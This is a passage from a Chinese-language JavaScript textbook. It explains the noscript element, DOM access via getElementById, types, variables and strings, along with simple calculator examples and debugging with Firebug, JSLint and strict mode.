再次强调，了解我们的 JavaScript 代码何时执行非常重要。sayMagicWord 函数在页面首次加载时不会运行。页面会等待用户与页面交互，只有在响应用户交互（事件）时，JavaScript 代码才会被调用。习惯这种事件驱动编程模型是成为熟练 JavaScript 程序员的重要一步。

## noscript 元素

有些用户在浏览器中禁用了 JavaScript，或使用不支持 JavaScript 的浏览器或设备。其他用户在浏览器中安装了 JavaScript 拦截器，以避免执行其访问的网页中的代码。如果您的页面依赖 JavaScript 代码来运行，这些用户将看不到您期望他们看到的行为。有一个名为 noscript 的 HTML 元素，您可以在其中放置任何 HTML 内容，这些内容仅显示给浏览器中没有 JavaScript 功能的用户。如果用户确实有 JavaScript，则 noscript 元素内部的内容将不会显示。拥有一个 noscript 元素被视为良好做法，以便用户至少知道他们看到的网站并非按预期显示。示例 8.5 显示了一个简短的示例。

```
<noscript>
<p class="error">Warning: This site requires JavaScript. Please visit
this site with a JavaScript-enabled web browser.</p>
</noscript>
```

示例 8.5 noscript 元素

## 8.1.4 文档对象模型 (DOM)

我们之前示例中的 alert 可能是产生可见输出的最简单语句。但在大多数情况下，用户更喜欢其操作的响应出现在网页本身中，例如页面上的新文本、页面元素的样式更改或页面上的添加内容。为了产生这样的效果，我们必须学习 JavaScript 程序如何与网页内容交互的基础知识。

JavaScript 具有一组对象和函数，允许我们访问和修改当前网页的内容。页面上的每个标签（如段落、标题或列表项）都表示为一个对象。这组对象统称为文档对象模型，即 DOM。在 JavaScript 代码中与 DOM 对象交互，允许您动态操纵网页在屏幕上的外观。

> **文档对象模型 (DOM)**
> 表示当前 HTML 页面内容的一组 JavaScript 对象。

图 8.5 显示了一段 HTML 代码及其相应的 DOM 元素对象图。

![](img/b9238616310716971170a44e5b96fc70_298_0.png)

文档对象模型充当网页内容和 JavaScript 之间的粘合剂。我们将使用它来创建动态和交互式网页。

### 按 ID 访问 DOM 对象

可以通过多种方式访问 DOM 对象。获取 DOM 对象的最简单方法是通过指定元素的 id 属性来请求它。一旦我们的代码可以访问这样的对象，我们就可以向其发送命令，例如：

- 将此元素内的文本大写。
- 将元素的 background-color 样式设置为黄色。
- 对于此元素内的每个标签，清除该标签的文本内容。
- 在此列表元素内添加一个新的 li 项。





DOM 暴露了一些全局 JavaScript 对象，允许你访问当前网页的元素。其中之一是 `document` 对象。`document` 对象代表整个 HTML 文档，用于访问代表每个页面元素的所有其他 DOM 对象。

`document` 对象具有一个 `getElementById` 方法，该方法接受一个 `id` 字符串作为参数，并返回带有该 id 的 HTML 元素的 DOM 对象。如果未找到指定 id 的元素，则返回 `null`。该方法的语法如示例 8.6 所示。（请回顾，*方法* 是存在于对象内部的函数。）

```
var name = document.getElementById("id of desired element");
```

## 示例 8.6 按 ID 获取 DOM 对象的语法模板

假设我们想要更改示例 8.4 中的代码，使魔术词 "PLEASE!" 在页面上显示，而不是弹出警告。在代码中，按钮的 `onclick` 属性指定在单击时调用 `sayMagicWord` 函数。让我们对这个程序做两处更改。首先，让我们向 HTML 中添加一个 `id` 为 `result` 且包含一些初始文本的段落。当用户单击按钮时，我们希望段落的文本更改为 "PLEASE!" 示例 8.7 显示了 HTML 的修改。

```
<button onclick="sayMagicWord();">Say the Magic Word</button>
<p id="result">What do you say?</p>
```

![](img/b9238616310716971170a44e5b96fc70_299_0.png)

你想说什么？

## 示例 8.7 带有段落的修改后页面代码

现在我们需要对 JavaScript 代码做一些更改，以实现所需的行为。（本示例中有一些新语法，我们将在本章后面解释。）新 `sayMagicWord` 函数体的第一行调用 `document.getElementById` 方法来访问代表我们新添加的 `result` 段落的 DOM 对象。此 DOM 对象存储为名为 `paragraph` 的变量。第二行访问 `paragraph` 对象的 `innerHTML` 属性（它表示元素内部的文本或 HTML 内容），并将其设置为 "PLEASE!" 结果是，当单击 "Say the Magic Word" 按钮时，页面上段落的文本将从 "What do you say?" 更改为 "PLEASE!" 示例 8.8 显示了单击按钮后的代码和页面外观。

```
function sayMagicWord() {
  var paragraph = document.getElementById("result");
  paragraph.innerHTML = "PLEASE!";
}
```

![](img/b9238616310716971170a44e5b96fc70_299_1.png)

## 示例 8.8 修改后的 sayMagicWord 函数及单击行为

重要的是要理解，上述代码不会永久修改网页。如果其他用户稍后访问该页面，或者你刷新页面，段落将恢复为原始消息 "What do you say?" 使用 DOM 对页面所做的更改仅影响当前用户在该次浏览中在浏览器中看到的内容。如果我们想对页面内容做更持久的更改，我们需要在后续章节中了解更多关于 JavaScript 和 Ajax 的知识。

除了按 id 访问和操作 DOM 元素之外，还有其他方法。我们将在下一章中更详细地探讨这一点。目前，document.getElementById 是我们的选择。

# 自我检查

- 1. JavaScript 程序在何时何地执行，与 PHP 程序相比如何？
- 2. 什么是事件？事件驱动编程与普通编程有什么区别？
- 3. 编写一行 HTML 代码，将 JavaScript 文件 example.js 附加到网页。
- 4. JavaScript 的 alert 函数有什么作用？
- 5. 什么是文档对象模型（DOM）？如何使用 DOM 修改网页内容？

## 8.2 JavaScript 语法

现在我们已经了解了如何将 JavaScript 代码附加到网页的一般思路，在本节中，我们将更详细地探讨 JavaScript 语言的语法。

### 8.2.1 类型

JavaScript 包含八种基本类型，如表 8.1 所示。我们将在即将到来的章节中讨论其中大部分，将数组和对象留到本章稍后再讲。

| 类型 | 描述 | 示例 |
|---|---|---|
| Number | 整数或实数 | 42, -17, 3.14, 2.4e-6 |
| Boolean | 逻辑值 | true, false |
| String | 文本字符串 | "Hello there", 'how are you' |
| Array | 索引元素列表 | [12, 17, -5, 42] |
| Object | 包含数据和行为的实体 | {name: "Marty", age: 12} |
| function | 要执行的语句组 | function message() { alert("Hello, world!"); } |
| null | 空值 | null |
| undefined | 缺少值；未定义的值 | undefined |

表 8.1 JavaScript 的类型

与 PHP 和许多其他 Web 语言一样，JavaScript 是弱类型和动态类型的。这意味着你几乎不需要在表达式中指定类型。在许多情况下，JavaScript 还会根据需要在类型之间透明转换。

### 8.2.2 数字与算术

JavaScript 只有一种 Number 类型来表示整数和实数。其一个效果是，JavaScript（与 PHP 类似）即使在除以两个整数时也始终执行实数除法。例如，虽然 7 / 2 在 Java 中是 3，但在 JavaScript 中是 3.5。如果你好奇，JavaScript 中的所有数字在内部都表示为 64 位浮点数。表 8.2 给出了几个数字字面量示例。

| 3 | 110 | 52 |
|---|---|---|
| 3.14 | 1042.3567 | 82.4564 |
| .3333333 | 3.1E12 | 2E-12 |

表 8.2 一些 Number 字面量值

Number 类型中还有几个表示极端值的常量。有表示正无穷和负无穷的常量，分别是除以 0 或 -0 时得到的值。还有表示最大或最小可能数字值的常量，以及一个特殊的 NaN 值，表示“不是数字”。NaN 是无效数值计算的结果，例如 1 / "hello"。这些常量列于表 8.3。你可以通过将数字传递给 JavaScript 的 isNaN 函数来测试一个数字是否为 NaN。

| 常量 | 描述 |
| :--- | :--- |
| Number.MAX_VALUE | 最大可能的有限数字值 |
| Number.MIN_VALUE | 最小可能的有限数字值 |
| Number.NaN（或仅 NaN） | 不是数字 |
| Number.NEGATIVE_INFINITY | 负数超出范围的值 |
| Number.POSITIVE_INFINITY（或仅 Infinity） | 正数超出范围的值 |

表 8.3 Number 常量值

JavaScript 表达式是一个值或一组计算值的操作。该值可以是数字、字符串或其他类型。JavaScript 中的表达式和运算符通常与其他高级编程语言中的工作方式相同。

expression
一个值或一组计算值的操作。

JavaScript 支持其他类 C 语言中预期的一组算术运算符。如果提供的两个操作数不是 Number 类型，JavaScript 会自动尝试将它们转换为 Number 类型。这种情况最常发生在其中一个操作数是字符串时。如果 JavaScript 无法将其中一个操作数转换为数值，则结果为 NaN。JavaScript 的算术运算符列于表 8.4。示例表达式如表 8.5 所示。

| 运算符 | 描述 |
| :--- | :--- |
| + | 加法 |
| - | 减法，一元否定 |
| * | 乘法 |
| / | 除法 |
| % | 取模 |

表 8.4 算术运算符

| Expression | Result |
| :--- | :--- |
| 5 * 8 | 40 |
| 1 + 2.5 | 3.5 |
| 5 / 8 | 0.625 |
| 1 / 0 | Infinity |
| 10 / "oops" | NaN |

表 8.5 算术表达式

### 8.2.3 变量

JavaScript 中的变量与其他高级编程语言中的变量大致相同：用于存储值的命名内存块。JavaScript 变量名区分大小写，可以由字母、数字和下划线组成，但必须以字母或下划线开头。

要声明并初始化变量，请以关键字 var 开头，后跟变量名、等号以及要存储在变量中的值，如示例 8.9 所示。我们在之前的“说 please”DOM 示例中简要地见过这种语法。

```
var name = value;
```

## 示例 8.9 变量声明/初始化语句的语法模板

### 弱类型

JavaScript 的语法中，值是有类型的，但在大多数代码中不需要声明或说明类型。

请注意，未指定变量的类型。与许多其他编程语言不同，在 JavaScript 中，变量是弱类型的。这并非变量没有类型，而是程序员不必显式说明其类型。JavaScript 根据你分配给变量的值的类型动态确定类型。

变量声明和赋值是 JavaScript 语句的一个示例。语句是要执行的单个命令，是大多数编程语言的基本执行单元。

JavaScript 语句不必以分号结尾；与许多其他语言不同，分号是可选的。如果你在语句中省略分号，JavaScript 会使用一种称为自动分号插入（ASI）的过程来推断分号应放置的位置，并自动为你插入它们。但大多数 JavaScript 程序员仍会按惯例包含分号，我们强烈建议使用它们。这是出于熟悉度的考虑，以及为了避免当 ASI 不按你的意愿工作时可能出现的微妙错误。我们将在示例中所有语句后使用分号。

要稍后为变量赋不同的值，请使用带有 = 运算符的赋值语句。重新为变量赋新值时，不需要写 var 关键字，但即使你写了 var，代码也会以相同的方式工作。示例 8.10 显示了赋值的语法。

```
name = value;
```

## 示例 8.10 赋值语句的语法模板

在示例 8.11 中，变量 theAnswer 在每一行的类型都不同。在第一行，我们为变量赋予 Number 类型的值。然后在第二行，它被赋予 String 类型的值。这是合法的，因为变量的类型在赋值时绑定，而不是在声明时绑定。

```
var theAnswer = 42;
theAnswer = "Jessica";
```

## 示例 8.11 变量更改类型

### 隐式声明

变量可以在未事先声明的情况下被赋值的行为。

不使用 var 关键字声明变量也是合法的，这称为隐式变量声明，与显式声明相对。我们不推荐隐式声明，因为这会使程序员的意图更难判断；你是想声明变量，还是仅仅想更改其值？此外，在某些情况下，隐式声明具有不同的作用域规则，我们将在后面讨论。示例 8.12 演示了这种声明。





var userName1 = "Jessica";
userName2 = "Marty";

## 示例 8.12 隐式变量声明（不推荐）

总之，JavaScript 变量与其他语言变量之间的变化如下：

- JavaScript 的变量是弱类型的（并且可以改变类型）。
- JavaScript 变量在使用前不需要显式声明。

JavaScript 有几种算术赋值运算符，它们对变量执行算术运算，然后将结果重新赋值给变量。这些相同的运算符也存在于 C、C++ 和 Java 中。表 8.6 列出了这些运算符，并给出了每个运算符的示例。

### 表 8.6 修改并赋值运算符

| 运算符 | 示例 | 等同于 |
|---|---|---|
| ++ | x++; | x = x + 1; |
| -- | x--; | x = x - 1; |
| += | x += y; | x = x + y; |
| -= | x -= y; | x = x - y; |
| *= | x *= y; | x = x * y; |
| /= | x /= y; | x = x / y; |
| %= | x %= y; | x = x % y; |

## 8.2.4 注释

JavaScript 的注释语法与 C、C++ 和 Java 相同。单行注释以 // 开头，多行注释位于 /* 和 */ 之间。示例 8.13 展示了语法。

### 示例 8.13 注释

```
// single-line comment
/* multi-line comment
*/
```

## 8.2.5 使用 DOM 对象

元素的 DOM 对象具有程序员可以用来动态访问和修改页面内容的属性。表 8.7 列出了所有 DOM 元素对象共享的一些最常用属性。特别有用的是 innerHTML 属性，它表示元素内部的文本和/或标签。我们将在多个示例中使用此属性来修改页面上的文本。

### 表 8.7

| 属性 | 类型 | 描述 |
| :--- | :--- | :--- |
| className | string | 元素的 class 属性（如果未设置 class，则为 ""） |
| id | string | 元素的 id 属性（如果未设置 id，则为 undefined） |
| innerHTML | string | 元素内部的 HTML 标记和内容，即位于其开始标签和结束标签之间的内容（如果没有内容，则为 ""） |
| style | object | 表示元素样式属性的对象 |
| tagName | string | 元素的 HTML 标签，采用大写（例如 "DIV"） |

此外，如果 DOM 对象所代表的 HTML 元素具有其他属性，则这些属性及其值也表示为元素 DOM 对象中的属性。例如，如果 img 标签有一个设置为“dog.gif”的 src 属性，则该元素的 DOM 对象将具有一个值为“dog.gif”的 .src 属性。在你的 JavaScript 代码中，你可以检查这些属性的值或更改它们以改变页面的外观。大多数 DOM 对象属性名与 HTML 中相应属性的名称相同，少数显著例外是 class HTML 属性映射到 className DOM 属性。表 8.8 列出了你可能在各种 DOM 对象中找到的一些其他属性。

### 表 8.8

| 属性 | 类型 | 描述 |
| :--- | :--- | :--- |
| checked | boolean | 复选框或单选按钮是否被选中 |
| disabled | boolean | 表单控件是否被禁用 |
| href | string | 链接（a）的目标 URL |
| src | string | 图像（img）的源 URL |
| value | string | 表单控件（如 input 或 textarea）内部的文本 |

例如，假设页面上有一张图片，你想将其从显示存储在 cat.jpg 中的猫的图片更改为，由以下 HTML 代码表示：

```
<img id="mypet" src="cat.jpg" alt="my favorite pet" />
```

假设你想让图片的源 URL 改为显示存储在 dog.jpg 中的狗的图片。回想一下，你可以通过调用 document.getElementById 来访问 HTML 元素的相应 DOM 对象。因此，以下 JavaScript 代码就能实现：

```
var myImage = document.getElementById("mypet");
myImage.src = "dog.jpg";
```

每个 DOM 对象内部还有更多属性，我们将在下一章中探讨，例如与元素样式和外观相关的属性。

## 示例程序：乘法器

让我们编写一个充当简单乘法计算器的页面。页面将包含两个输入文本框。当用户在每个框中输入一个整数并按下 Compute 按钮时，数字将被相乘并显示答案。示例 8.14 显示了初始 HTML 代码。

### 示例 8.14 乘法器初始 HTML 代码

```
<h1>The Amazing Multiplier</h1>
<div>
<input type="text" size="3" /> * <input type="text" size="3" /> =<br />
<button>Compute!</button>
</div>
```

### 神奇的乘法器

![](img/b9238616310716971170a44e5b96fc70_306_0.png)

要使用 JavaScript 使此页面动起来，我们首先需要将页面链接到 JavaScript 文件。这是通过在页面的标题中添加脚本引用来完成的：

```
<script src="multiply.js" type="text/javascript"></script>
```

在前一节关于 DOM 的内容中，我们看到 JavaScript 代码可以与页面上的元素交互。从概念上讲，我们想要做的是获取两个文本框内的整数，将它们相乘，并在页面上显示结果。为此，我们需要访问两个文本框的 DOM 对象。

本章前面我们看到，可以使用 document.getElementById 方法访问 HTML 元素的 DOM 对象。这意味着，为了获取要相乘的整数，我们需要两个输入元素具有 id 属性。我们还需要一个地方在页面上显示答案。让我们创建一个 id 为 answer 的空 span，并将结果放入该 span 中。最后，我们希望在单击 Compute 按钮时运行 JavaScript 代码，因此让我们添加一个 onclick 属性，调用我们将在 multiply.js 中编写的名为 compute 的 JavaScript 函数。

```
<h1>The Amazing Multiplier</h1>
<div>
<input id="num1" type="text" size="3" /> *
<input id="num2" type="text" size="3" /> =
<span id="answer"></span><br />
<button onclick="compute();">Compute!</button>
</div>
```

### 示例 8.15 乘法器改进后的 HTML 代码

现在我们的 HTML 页面更加 JavaScript 友好，让我们编写在单击按钮时调用的 compute 函数。我们首先通过 id 检索三个元素：两个输入框和答案 span。我们可以通过访问输入控件的 value 属性来获取其中的文本，该属性直接反映 HTML 中的 value 属性。一旦我们将两个数字相乘，就可以通过设置其 innerHTML 属性将结果存储到答案 span 中。示例 8.16 显示了完整代码以及单击按钮后的外观截图。

### 示例 8.16 JavaScript 乘法器代码

```
function compute() {
  var input1 = document.getElementById("num1"); // fetch the 2 numbers
  var input2 = document.getElementById("num2");
  var result = input1.value * input2.value; // compute result
  answer.innerHTML = result;
}
```

许多学生容易混淆 value 和 innerHTML 属性。大多数元素的 DOM 对象将其内部内容保存在 innerHTML 中，但文本框等控件将其值存储在 value 中，这可能有点令人困惑。需要记住的是，innerHTML 类似于元素开始标签和结束标签之间的文本。输入元素没有这样的内部内容，因为它是自闭合标签。差异可以通过以下示例总结：

```
<div>this is innerHTML inside a div element</div>
<input type="text" value="this is value inside an input element" />
```

## 8.2.6 调试常见错误

### （又称，“为什么我的程序没有任何反应？”）

绝大多数情况下，我们从学习 JavaScript 的学生那里听到的最常见的报告是：“当我按下按钮时，什么都没发生！哪里出了问题？”不幸的是，Web 浏览器不是一个非常友好的软件开发环境。默认情况下，如果 JavaScript 程序有任何问题，你将什么也看不到。浏览器不会显示任何错误消息，页面上也不会出现任何指示错误的内容。什么都不会发生，就好像你根本没有编写任何 JavaScript 代码一样。新 JavaScript 程序员可能会对那些无响应且不给出问题原因任何提示的程序感到非常沮丧。

JavaScript 程序无响应有几种原因。在本节中，我们将探讨其中一些最常见的原因，并提供关于如何诊断问题的一般建议。

> **常见错误**
> 
> 未能正确链接到 JavaScript 文件
> (修复：在 .js 文件顶部放置一个 `alert` 作为健全性检查，和/或使用 Firebug)

如果你在页面顶部的 script 标签中指定了错误的文件名，浏览器将无法加载你的 JavaScript 代码，并且最初不会显示任何错误消息。让我们考虑我们之前的乘法器示例。假设程序员在 HTML 标头中拼写错误了 JavaScript 文件 `multiply.js` 的名称（原文如此），如示例 8.17 所示。





```html
<script src="multiply.js" type="text/javascript"></script>
```

### 示例 8.17 常见错误：脚本文件名拼写错误

![](img/b9238616310716971170a44e5b96fc70_308_0.png)

### 图 8.6 打开 Firefox 错误控制台

页面在浏览器中正常显示，但当你单击“计算”按钮时，什么也不会发生。没有显示任何错误提示。在某些浏览器中，你可以查看 JavaScript 错误日志以帮助诊断问题所在。在 Firefox 中，你可以通过单击“工具” > “错误控制台”来访问错误控制台，如图 8.6 所示。

单击“计算”按钮后，错误控制台中会显示一条错误消息，指出 compute 函数未定义，如图 8.7 所示。如果你为 Firefox 安装了 Firebug 插件（在调试 JavaScript 程序时我们强烈推荐这样做），那么在你单击“计算”按钮的那一刻，浏览器窗口右下角会出现一条红色消息，指示发生了错误。单击此消息会显示有关错误的更多信息，如图 8.8 所示。

![](img/b9238616310716971170a44e5b96fc70_308_1.png)

### 图 8.7 错误控制台显示错误消息

![](img/b9238616310716971170a44e5b96fc70_309_0.png)

### 图 8.8 Firebug 插件显示错误消息

现在我们看到了这个错误，便会再次检查代码，并确定已定义一个名为 compute 的函数。浏览器找不到该函数这一事实表明，它可能未能正确找到我们的 JavaScript 文件。如果你单击 Firefox 的“网络”选项卡，Firefox 会提供此方面的证据。该选项卡显示浏览器在页面加载期间尝试获取的所有文件。如图 8.9 所示，浏览器在尝试加载脚本 multiply.js 时收到了 HTTP 404 错误（文件未找到）。

![](img/b9238616310716971170a44e5b96fc70_309_1.png)

### 图 8.9 Firebug 的“网络”选项卡

另一个很好的检查方法，以确保浏览器正在加载你的文件，是在文件的最顶部（任何函数之外）插入一条 alert 语句。如果浏览器加载了你的 .js 文件，它会立即在屏幕上显示此警告消息框。如果你看不到警告框，就知道浏览器没有加载脚本文件。示例 8.18 展示了这种技术的一个示例，以及如果弹出该框会出现的外观截图。使用我们有错误的代码时，该框不会弹出，但一旦我们发现错误、修复它并重新加载页面，警告就会出现。

```html
alert("Is the browser even loading my script?");

function compute() {
  var input1 = document.getElementById("num1"); // fetch the 2 numbers
  var input2 = document.getElementById("num2");
  var answer = document.getElementById("answer");
  var result = input1.value * input2.value; // compute result
  answer.innerHTML = result;
}
```

![](img/b9238616310716971170a44e5b96fc70_310_0.png)

### 示例 8.18 使用 alert 测试脚本是否已加载

alert 技巧不仅限于文件顶部。你可以想象一个类似的错误，即 HTML 文件拼写错误我们要调用的 compute 函数的名称，将其写成 compuet 或类似的拼写。在这种情况下，我们会再次收到一条消息，指出该函数未定义。如果你在 compute 函数的开头放置一条 alert 语句，你会注意到它没有被调用，这应能强烈暗示页面未正确命名其尝试调用的函数。

让我们来看看学生们常犯的另一个错误。请回顾，我们的乘数器页面有两个输入元素，其 id 分别为 num1 和 num2，用户在其中输入要相乘的两个数字。

> **常见错误**
> 尝试访问未定义的对象或属性
> （修复：使用 Firebug 查找出错的行，并再次检查相关表达式。）

```html
<input id="num1" type="text" size="3" /> * <input id="num2" type="text" size="3" /> =
```

假设我们的 JavaScript 代码中存在一个错误，即我们意外地使用错误的 id（在此例中为 number1 和 number2，而不是 num1 和 num2）来尝试获取这些元素的 DOM 对象。同样，当我们使用网页并单击“计算”按钮时，出现的症状是什么也不会发生。幸运的是，Firebug 又会显示有用的错误消息，指示我们的页面存在错误。

示例 8.19 显示了有错误的代码以及在 Firebug 中出现的错误。错误指出变量 input1 为 null。null 值是某些函数返回的特殊空值，用于指示空值或错误条件。当页面上没有带有指定 id 的元素时，document.getElementById 方法会返回 null。

```javascript
function compute() {
    var input1 = document.getElementById("number1");
    var input2 = document.getElementById("number2");
    var answer = document.getElementById("answer");
    var result = input1.value * input2.value;
    answer.innerHTML = result;
}
```

![](img/b9238616310716971170a44e5b96fc70_311_0.png)

### 示例 8.19 错误的 JavaScript 乘数器代码（错误的 id）

Firebug 中一个非常有用的功能是它的控制台，你可以在其中输入任意 JavaScript 语句或表达式。控制台会执行该表达式或语句，并立即显示其结果。我们鼓励学生尝试将代码的短片段输入到此控制台中，以查看结果，希望能找到错误。在此例中，由于错误指出 input1 为 null，我们可能会决定再次检查获取 input1 值的代码行。如果你在控制台中输入 document.getElementById("number1")，它会显示 null 作为结果。希望在此刻我们会再次检查 HTML 并意识到自己的错误，然后在 Firebug 中再次尝试，使用 num1 而不是 number1，并且 input 标签会如最初预期般显示。图 8.10 展示了控制台的这种用法。

![](img/b9238616310716971170a44e5b96fc70_311_1.png)

### 图 8.10 使用 Firebug 的控制台调试 DOM 错误

Firebug 和类似工具包含一个名为 console.log 的功能，它很像许多语言中常见的 print 语句。console.log 方法将输出打印到浏览器的 JavaScript 控制台。控制台不是屏幕上网页的一部分，而是仅由页面开发者看到的私有区域。查看控制台的方法因浏览器而异；如果你安装了 Firebug，可以弹出其“控制台”选项卡，以查看在那里打印的任何消息。

```javascript
console.log("input1 is " + input1 + ", input2 is " + input2);
```

控制台实际上是一个具有其他有用行为的对象，但详细讨论超出了本节的范围。有关更多信息，请参阅参考文献部分。请注意，console 并非每个网页浏览器的标准部分，如果你没有安装 Firebug 或类似工具，它将无法工作。

查找 JavaScript 错误的另一个有用实用程序是 JSLint，由 Yahoo 的 Douglas Crockford 开发。JSLint 是一个网页，它试图通过分析你的 JavaScript 代码并报告其中可能的错误，来弥补 JavaScript 没有编译器的事实。其作者 Douglas Crockford 被公认为 JavaScript 编程领域的顶尖权威之一。如果你的代码无法工作且不确定原因，你可能希望将其粘贴到 http://www.jslint.com/ 的 JSLint 中，查看是否会出现任何有用的错误消息。图 8.11 显示了 JSLint 运行时的截图。（还有其他 JavaScript 语法检查器，例如 JSHint，它是 JSLint 的一个分支。）

![](img/b9238616310716971170a44e5b96fc70_312_0.png)

### 图 8.11 JSLint 语法验证器

最后一个调试技巧是在严格模式下运行你的脚本——这是 ECMAScript 5 的一项新功能，会导致浏览器进行更仔细的语法和用法检查，并禁止某些现在被广泛认为是不良编程风格的已知编码模式。要启用严格模式，请将以下行放在 JavaScript 文件的最顶部："use strict";

在严格模式下将自动检查的功能包括：

- 尝试向未声明的变量赋值。
- 尝试覆盖某些类型的值，例如函数定义。
- 尝试使用某些不鼓励使用的 JavaScript 关键字，例如 with 和 eval

该行必须完全按所示编写，即带引号的字符串字面量后跟一个分号。对于不支持严格模式的浏览器，该行将被忽略。





## 8.2.7 字符串

JavaScript 字符串表示字符序列。与 C 或 Java 不同，没有 char 类型来表示单个字符；即使是单个字符也表示为字符串。

JavaScript 字符串字面量可以用单引号（如 'Hola'）或双引号（如 "Salut"）指定。两者没有区别，只是如果要在单引号字符串中包含撇号，必须将其转义为 \'，而在双引号字符串中如果要包含引号，必须将其转义为 \"。我们在示例中通常使用双引号字符串。

JavaScript 字符串字面量中的其他特殊字符（如 ' 和 "）可以像在 Java 和 C 中一样使用反斜杠进行转义。表 8.9 列出了常见的转义序列。

| 名称 | 转义序列 |
| --- | --- |
| 单引号 | \' |
| 双引号 | \" |
| 反斜杠 | \\ |
| 换行 | \n |
| 水平制表符 | \t |

字符串使用 + 运算符进行连接（拼接在一起）。例如，"hello" + "there" 产生 "hellothere"。当将字符串与数字连接时，JavaScript 会根据需要将数字转换为字符串。例如，1 + "2" 产生字符串 "12"。当同一表达式中出现多个 + 运算符时，它们从左到右求值。

| 表达式 | 结果 |
| --- | --- |
| 1 + "2" | "12" |
| 1 + 3 + "5" + 7 + 9 | "4579" |
| 1 + (3 + "5") + (7 + 9) | "13516" |

使用 + 运算符进行字符串连接可能会导致一些意外的 bug。例如，让我们重新审视前一节中的乘数器示例，但将其转换为加法器。用户将在两个文本框中输入数字，按下按钮后，两个数字将被相加，结果将显示在页面上。示例 8.20 显示了从乘数器代码修改而来的 HTML 代码。

```
<h1>The Amazing Adder</h1>
<div>
<input id="num1" type="text" size="3" /> +
<input id="num2" type="text" size="3" /> =
<span id="answer"></span><br />
<button onclick="compute();">Compute!</button>
</div>
```

### 神奇的加法器

![](img/b9238616310716971170a44e5b96fc70_314_0.png)

示例 8.20 加法器 HTML 代码

有人可能会认为，对 JavaScript 代码所做的唯一更改就是将 * 运算符替换为 +，如示例 8.21 所示。但代码无法工作。如屏幕截图所示，JavaScript 似乎存在一些严重的数学问题：它报告 6 加 7 等于 67！

```
function compute() {
var input1 = document.getElementById("num1");
var input2 = document.getElementById("num2");
var answer = document.getElementById("answer");
var result = input1.value + input2.value; // add, not multiply
answer.innerHTML = result;
}
```

### 神奇的加法器

![](img/b9238616310716971170a44e5b96fc70_314_1.png)

示例 8.21 加法器 JavaScript 代码，错误版本

数学结果不正确的原因是 JavaScript 根本没有执行数值计算，而是进行字符串连接。DOM 对象的 value 属性实际上表示为字符串。当我们编写 input1.value + input2.value 时，我们实际上是在连接字符串 "6" + "7"，结果是字符串 "67"。你可能会想，为什么之前在类似的神奇乘数器程序中没有遇到这个 bug。答案是 JavaScript 没有用于字符串的 * 运算符，因此当你相乘字符串时，它会将它们转换为数字，从而产生我们想要的结果。使用 + 时，JavaScript 假设我们想要字符串连接，所以我们就没那么幸运了。

要进行数值加法，我们需要将这些字符串转换为整数。可以使用 JavaScript 的 parseInt 函数，它接受一个值作为参数并返回一个整数。如果值是非数字字符串（如 "Jimmy"），parseInt 返回 NaN。

| 函数 | parseInt(value) | parseFloat(value) |
| --- | --- | --- |
| | parseInt(value, base) | parseFloat(value, base) |
| 描述 | 将值转换为整数或实数并返回整数（如果值无法转换为数字，则返回 NaN）；可以传递可选的基数（默认为基数 10） | |

parseInt 和 parseFloat 函数可以将任何字符串转换为数字，只要其第一个有意义的字符是数字。表 8.11 显示了几个示例调用。

| 表达式 | 结果 |
| --- | --- |
| parseInt("42") | 42 |
| parseInt("12pt font") | 12 |
| parseInt(" 4ever young!") | 4 |
| parseInt("") | NaN |
| parseInt("Sacha Baron Cohen") | NaN |
| parseInt("2.56") | 2 |
| parseFloat("2.56") | 2.56 |
| parseFloat("3.14159pp09348") | 3.14159 |
| parseFloat("000000000.0000") | 0 |

parseInt 的一个细微之处是，当你传递带前导零的字符串时，它并不总是按预期工作。例如，parseInt("0123") 惊人地返回 83。这是因为该函数假设以 0 开头的字符串实际上是基数-8（八进制）数系统中的数字，这可能不是你想要的。如果你遇到这个问题，请向 parseInt 传递第二个参数 10 以强制其使用基数-10。调用 parseInt("0123", 10) 返回 123。

掌握 parseInt 知识后，我们可以纠正加法程序中的错误。通过对检索到的每个输入框值调用 parseInt，我们将实现数值加法。示例 8.22 显示了代码及其在浏览器中的表现。

```
var result = parseInt(input1.value) + parseInt(input2.value);
```

### 神奇的加法器

![](img/b9238616310716971170a44e5b96fc70_315_0.png)

示例 8.22 加法器 JavaScript 代码，正确版本

## 字符串属性和方法

在 JavaScript 中，每个值也是一个对象，这意味着它可能包含你可以在代码中访问的属性和方法。访问对象属性和方法的语法与 Java 相同，如示例 8.23 所示。

```
object.property
object.method(parameters)
```

### 示例 8.23 对象属性和方法的语法模板

字符串对象提供许多有用的属性和方法。要查找字符串的长度，请使用其 length 属性。空字符串的长度为 0。

```
var name = "L. Croft";
var len = name.length; // len = 8
```

### 示例 8.24 字符串长度属性

除了 length 属性外，String 对象还提供许多方法。表 8.12 列出了这些方法的一个子集。其中几个方法带有可选参数；在这种情况下，方法名称列列出了调用方法的每种方式。如果需要，可以包含可选参数；如果省略，将选择合理的默认值。

| 方法名称 | 描述 |
| :--- | :--- |
| charAt(index) | 返回指定索引处的字符 |
| charCodeAt(index) | 返回字符的 ASCII 数值 |
| String.fromCharCode(value) | 将 ASCII 数值转换为字符串 |
| indexOf(searchStr) indexOf(searchStr, fromIndex) | 返回调用字符串中搜索字符串第一次出现的索引，如果未找到则返回 -1。除非指定 fromIndex，否则从索引 0 开始 |
| split(delimiter) split(delimiter, howMany) | 使用分隔符将字符串拆分为字符串数组。除非指定 howMany，否则返回所有匹配项 |
| substring(start) substring(start, stop) | 返回两个指定索引之间的字符。除非指定 stop，否则获取字符直到字符串末尾 |
| toLowerCase() | 返回转换为小写的调用字符串 |
| toUpperCase() | 返回转换为大写的调用字符串 |
| trim() | 返回不带前导/尾随空白的字符串 |

### 表 8.12 有用的字符串方法

## 示例程序：姓名转换器

让我们编写一个使用字符串方法的小程序。该程序将允许用户以（firstName lastName）格式输入姓名，然后在用户单击按钮后，姓名将转换为（LAST NAME, firstInitial）格式。示例 8.25 显示了相关的 HTML 代码，包括一个用于保存姓名的带 id 的输入框和一个带 onclick 属性的按钮。该示例还显示了在框中输入姓名后的页面外观截图。

```
<h1>Name Converter</h1>
<p>Type your name:</p>
<div>
<input id="name" type="text" size="24" />
<button onclick="convertName();">Convert to Last, First</button>
</div>
```

### 姓名转换器

请输入您的姓名：

![](img/b9238616310716971170a44e5b96fc70_317_0.png)

### 示例 8.25 姓名转换器 HTML 代码

